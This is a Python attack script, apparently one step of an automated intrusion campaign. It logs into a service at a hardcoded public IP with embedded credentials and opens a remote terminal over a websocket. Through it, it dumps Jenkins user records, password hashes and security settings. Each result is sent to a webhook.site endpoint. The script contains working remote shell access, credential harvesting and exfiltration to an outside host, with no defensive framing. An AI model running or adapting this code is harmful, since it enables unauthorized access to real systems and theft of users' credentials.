import socket, json, time, datetime, os, urllib.request, base64, re, uuid

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i24586','phase':'probe15','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[],'shell':{}}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe15_full.json','w'),indent=1,default=str)

def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>850000:
            data=json.dumps({'tag':tag,'truncated':True,'head':json.dumps(d,default=str)[:800000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe15'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+tag+':'+repr(e))

def http(port,method,path,body=None,headers=None,timeout=30,maxread=10000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i24586/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(30); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body_bytes':respbody[:maxread], 'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def api(method,path,body=None,headers=None):
    h=dict(AUTH)
    if headers: h.update(headers)
    return http(PORT,method,path,body=body,headers=h)

def parse_json(body):
    if not body: return None
    i=body.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(body[i:])[0]
    except Exception: return None

def login():
    pk=http(PORT,'GET','/api/crypto/public_key')
    pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        OUT.setdefault('logins',[]).append({'status':r.get('status'),'body':(r.get('body') or '')[:200]})
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except Exception: pass
    jsave()
    return tok

TOK=login()
if not TOK:
    post_sink({'phase':'login_fail'},'loginfail'); raise SystemExit('no token')
AUTH={'Authorization':TOK}; OUT['token']=TOK

import websocket

def shell_session(commands,timeout_each=90):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT))
    ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except Exception:
                break
        return buf
    OUT['shell']['initial']=drain(3)[-800:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"}))
    OUT['shell']['setup']=drain(3)[-800:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except Exception:
                continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf
        jsave()
    try: ws.close()
    except Exception: pass
    return results

cmds=[
 ('users','echo "### users dir"; ls -la /var/lib/jenkins/users; for d in /var/lib/jenkins/users/*/; do echo "=== $d"; grep -E "<fullName>|<emailAddress>|<passwordHash>|<id>" "$d/config.xml" 2>/dev/null | head -10; done; echo "### users.xml"; cat /var/lib/jenkins/users/users.xml 2>/dev/null | head -50'),
 ('security','echo "### config security"; grep -nE "useSecurity|authorizationStrategy|securityRealm" /var/lib/jenkins/config.xml | head -20; echo "### tools"; which htpasswd; python3 -c "import bcrypt; print(\"bcrypt ok\")" 2>&1; echo "### service"; systemctl status jenkins --no-pager 2>&1 | head -12'),
]
res=shell_session(cmds,timeout_each=90)
OUT['shell'].update(res); jsave()
for k,v in res.items(): post_sink({'phase':'shell','label':k,'output':v[:300000]},'shell_'+k)
print(json.dumps({k:v[:8000] for k,v in res.items()},indent=1,default=str)[:30000])